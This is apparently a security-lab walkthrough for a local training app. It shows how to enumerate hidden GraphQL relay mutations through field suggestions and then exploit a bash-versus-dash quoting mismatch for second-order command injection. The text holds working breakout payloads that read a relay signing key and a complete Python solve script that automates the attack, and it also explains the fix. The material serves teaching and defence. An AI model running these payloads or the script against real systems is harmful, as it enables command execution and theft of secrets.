# Walkthrough — Fleet GraphQL: a relay task quoted for the wrong shell

**Account:** `marcus.chen` (Operator) · **APIs:** REST `http://127.0.0.1:8480/api/v2` and the fleet GraphQL
`http://127.0.0.1:8480/graphql/fleet` · **Worker:** `relay-gql-01` (Debian: the queue is written by bash 5.2,
the relay runs it with `/bin/sh` = dash)

The chain: **look up** the relays (REST) → **make** the fleet gateway name its relay mutations (field suggestions,
introspection is off) → **store** a task label (GraphQL `queueRelayTask`, quoted by bash) → **run** it on the relay
(GraphQL `flushRelayQueue`, run by dash). Two things meet: an environment-specific quoting mismatch, and
second-order injection.

## 1. Get a key and read the relays

1. Sign in to NexaOps as `marcus.chen`, open **My account → API access** (or **Developers**) and copy the key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   AUTH="Authorization: Bearer $NEXAOPS_API_KEY"
   fleet() { curl -s -H "$AUTH" -H "Content-Type: application/json" --data-binary @- "$NX/graphql/fleet"; echo; }
   ```

2. The OpenAPI document (tag **Fleet**) has `GET /v2/fleet/relay`:

   ```bash
   curl -s -H "$AUTH" $NX/api/v2/fleet/relay
   ```

   Two relays, `rly-ams1-…` (Amsterdam) and `rly-waw1-…` (Warsaw) — the ids change on every reset — each with
   `pending` tasks (none yet), `lastFlush` (none yet) and the note: "Tasks are queued on a relay and flushed to its
   upstream through the fleet gateway (GraphQL, /graphql/fleet)."

## 2. The way in: let the gateway name its mutations

3. The fleet gateway refuses introspection (`GraphQL introspection has been disabled …`, as in lab 37), but it
   still validates before it executes, and graphql-core suggests close field names. "Queued" and "flushed" are the
   words the REST note uses:

   ```bash
   fleet <<'Q'
   {"query": "mutation { queueRelay }"}
   Q
   fleet <<'Q'
   {"query": "mutation { flushQueue }"}
   Q
   ```

   `Did you mean 'queueRelayTask'?` and `Did you mean 'flushRelayQueue'?`. (`mutation { relay }` is too far from
   both names for a suggestion; the threshold grows with the length of what you type.)

4. Arguments and fields come the same way. `mutation { queueRelayTask(relay: "x") }` answers `Did you mean
   'relayId'?`, says that `relayId: ID!` and `label: String!` are required and that the result needs a selection;
   `{ task }` gets `Did you mean 'taskId'?`. The REST listing names the rest: a pending task has `taskId`, `label`,
   `command`, `queuedAt`, and `lastFlush` has `ran` and `output`.

## 3. Use the queue, and find out which shell runs it

5. Queue a task and flush:

   ```bash
   R=rly-ams1-...                              # from step 2
   fleet <<Q
   {"query": "mutation(\$r: ID!) { queueRelayTask(relayId: \$r, label: \"weekly sync (fra1)\") { taskId command } }", "variables": {"r": "$R"}}
   Q
   fleet <<Q
   {"query": "mutation(\$r: ID!) { flushRelayQueue(relayId: \$r) { ran output } }", "variables": {"r": "$R"}}
   Q
   ```

   The task is a command line, `nxo-relay --relay rly-ams1-… --label weekly\ sync\ \(fra1\)` — the label quoted
   with backslashes, the way bash's `printf %q` does it — and the flush prints `nxo-relay: rly-ams1-… forwarded
   "weekly sync (fra1)" to fra1-core-relay.nexaops.internal:7443 (sig …)`.

6. The label rule: `a;id`, `$(id)` and backticks get `label may not contain ; | & $ or backticks (120 characters
   at most).` But the argument's description says backslash escapes such as `\t` are decoded. Queue `probe\tA` (in
   JSON, `"probe\\tA"`) and flush:

   - stored: `nxo-relay --relay rly-ams1-… --label $'probe\tA'` — with a control character in the text, `%q`
     switches to ANSI-C quoting, `$'…'`;
   - forwarded: `"$probe\tA"` — a `$`, a backslash and a `t`, no tab.

   A bash would have turned `$'probe\tA'` back into `probe<TAB>A`. The relay's shell does not know `$'…'`: it read
   `$` (a lone `$` stays literal) followed by an ordinary single-quoted string, `'probe\tA'`, where backslashes
   mean nothing. That is POSIX sh — on Debian, dash. The queue was quoted for one shell and is run by another.

## 4. Execute the objective

7. Inside `$'…'`, bash escapes a quote as `\'`. Inside dash's plain single quotes a backslash is just a character,
   so `\'` *ends* the quoted string, and whatever follows is shell syntax. The label may not contain `'` or `;` as
   typed — but escapes are decoded before quoting, and the filter only reads the typed text:

   | typed | decoded | why |
   |---|---|---|
   | `\001` | control character U+0001 | forces `$'…'` quoting |
   | `\047` | `'` | becomes `\'`, which ends dash's quote |
   | `\073` | `;` | separators around the command |
   | `#` | `#` | comments out the closing `'` |

   ```bash
   fleet <<Q
   {"query": "mutation(\$r: ID!, \$l: String!) { queueRelayTask(relayId: \$r, label: \$l) { command } }", "variables": {"r": "$R", "l": "\\\\001\\\\047\\\\073ls conf\\\\073#"}}
   Q
   ```

   (The label is `\001\047\073ls conf\073#`; the JSON string `"\\001\\047\\073ls conf\\073#"` carries it, written
   here with the extra backslashes the unquoted heredoc removes.) Stored: `nxo-relay --relay rly-ams1-… --label
   $'\001\';ls conf;#'`. dash runs `nxo-relay … --label $\001\`, then `ls conf`, then a comment. Flush: the
   relay's line, then `relay-signing.key` and `relay.conf`.

8. Queue `\001\047\073cat conf/relay-signing.key\073#` and flush: the output holds `rsk-…`, the objective.

The flush as raw HTTP:

```http
POST /graphql/fleet HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

{"query":"mutation($r: ID!) { flushRelayQueue(relayId: $r) { ran output } }","variables":{"r":"rly-ams1-..."}}
```

## Why it works

`printf %q` is correct for bash: its output, read by bash, gives back exactly the original string. It is not
written for POSIX sh. As long as a label is printable, `%q` uses backslashes, which every sh understands, so the
mismatch hides in everyday use; a single control character makes it choose `$'…'`, and dash parses that
differently. The filter looked at the label before decoding, so the decoded quote and semicolons never met it.
And the label was stored first and run later, by a different request: second-order.

## How completion is detected

The worker checks every flush reply: the lab is solved when one contains the current relay signing key (rotated on
every reset) while the worker runs its vulnerable implementation. Nothing matches payload strings.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure** (the reset gives the relays new ids).
2. Queueing and flushing still work, and `probe\tA` now arrives as `probe<TAB>A`.
3. The breakout label is queued (the stored command line is the same), but the flush forwards it as text:
   `forwarded "\x01';cat conf/relay-signing.key;#"` — no command runs.

## Why the fix works

```python
# The decoded label is one argument of nxo-relay; no shell reads it, so no quoting is needed.
ctx.run(["sh", "bin/nxo-relay", "--relay", relay["relayId"], "--label", task["decoded"]])
```

Without a command line there is nothing to quote and no shell to disagree about quoting. Where a stored command
line cannot be avoided, quote for the shell that runs it — POSIX single quotes (`shlex.quote`) are understood by
every sh — run it with that shell explicitly, and validate the decoded text, not the typed one.

## Solution script

`labs/graphql-fleet-relay-quoting-chain/solve.py` runs the whole chain (Python 3, standard library only):

```bash
python3 labs/graphql-fleet-relay-quoting-chain/solve.py --url http://127.0.0.1:8480
```

```python
#!/usr/bin/env python3
"""Lab 61 solution: a relay task quoted for the wrong shell.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen and copies the API key from My account, reads a relay id from the Automation API, lets the
fleet gateway's field suggestions name its relay mutations, confirms that the relay's shell does not understand
bash's $'…' quoting, and queues labels whose decoded control character and quote break out of that quoting when the
queue is flushed. Standard library only.
"""
from __future__ import annotations

import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
CSRF = re.compile(r'name="csrf-token" content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"'
                  r'|value="([^"]+)"\s+name="csrf_token"')
# \001 is a control character, so bash's printf %q writes $'…'; \047 is ' and \073 is ;, written as escapes
# because the label may not contain ; as typed.
BREAKOUT = r"\001\047\073{command}\073#"


def fail(message: str) -> None:
    print(f"[-] {message}")
    sys.exit(1)


def api_key(base: str, username: str) -> str:
    """Sign in through the login page like a browser and copy the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = next(g for g in CSRF.search(page).groups() if g)
    form = urllib.parse.urlencode({"username": username, "password": PASSWORD, "csrf_token": token}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', opener.open(f"{base}/account", timeout=30).read().decode())
    if not match:
        fail(f"could not sign in as {username}")
    return match.group(1)


def call(method: str, url: str, key: str, body: bytes | None = None):
    request = urllib.request.Request(url, data=body, method=method, headers={"Authorization": f"Bearer {key}"})
    if body is not None:
        request.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            return response.status, response.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    base = parser.parse_args().url.rstrip("/")
    key = api_key(base, "marcus.chen")
    print("[+] API key of marcus.chen copied from My account")

    def fleet(query: str, variables: dict | None = None) -> dict:
        body = json.dumps({"query": query, "variables": variables or {}}).encode()
        status, raw = call("POST", f"{base}/graphql/fleet", key, body)
        if status != 200:
            fail(f"/graphql/fleet answered {status}: {raw.decode(errors='replace')}")
        return json.loads(raw)

    # 1. Automation API: the relays and their ids (rotated on every reset).
    status, raw = call("GET", f"{base}/api/v2/fleet/relay", key)
    if status != 200:
        fail(f"listing relays failed: {status}")
    relay = json.loads(raw)["relays"][0]["relayId"]
    print(f"[+] relay {relay}")

    # 2. The way in: introspection is off, but a near-miss mutation name gets "Did you mean …?".
    def suggested(guess: str) -> str:
        message = fleet("mutation { %s }" % guess)["errors"][0]["message"]
        match = re.search(r"Did you mean '(\w+)'", message)
        if not match:
            fail(f"no suggestion for {guess}: {message}")
        return match.group(1)

    queue, flush = suggested("queueRelay"), suggested("flushQueue")
    print(f"[+] fleet mutations: {queue}, {flush}")

    def run(label: str) -> list[str]:
        # 3. Queue the label (stored, quoted by bash), 4. flush the queue (run by the relay's /bin/sh).
        queued = fleet("mutation($r: ID!, $l: String!) { %s(relayId: $r, label: $l) { taskId command } }" % queue,
                       {"r": relay, "l": label})
        if queued.get("errors"):
            fail(f"{queue} refused: {queued['errors'][0]['message']}")
        print(f"[+] queued: {queued['data'][queue]['command']}")
        flushed = fleet("mutation($r: ID!) { %s(relayId: $r) { ran output } }" % flush, {"r": relay})
        if flushed.get("errors"):
            fail(f"{flush} refused: {flushed['errors'][0]['message']}")
        return flushed["data"][flush]["output"]

    # Fingerprint: a tab makes bash write $'probe\tA'; a shell without ANSI-C quoting forwards "$probe\tA".
    probe = run(r"probe\tA")
    if not any('"$probe\\tA"' in line for line in probe):
        fail(f"the relay's shell reads $'…' quoting: {probe}")
    print("[+] the relay's shell forwards $'…' literally: it is not bash (dash)")

    listing = [line.strip() for line in run(BREAKOUT.format(command="ls conf")) if re.fullmatch(r"[\w.-]+", line.strip())]
    print(f"[+] conf holds: {' '.join(listing)}")
    key_file = next((name for name in listing if name.endswith(".key")), None)
    if key_file is None:
        fail("no key file in conf")
    output = [line.strip() for line in run(BREAKOUT.format(command=f"cat conf/{key_file}"))]
    secret = next((line for line in output if re.fullmatch(r"rsk-[0-9a-f]{24}", line)), None)
    if secret is None:
        fail(f"the key was not in the flush output: {output}")
    print(f"[+] relay signing key: {secret}")


if __name__ == "__main__":
    main()
```
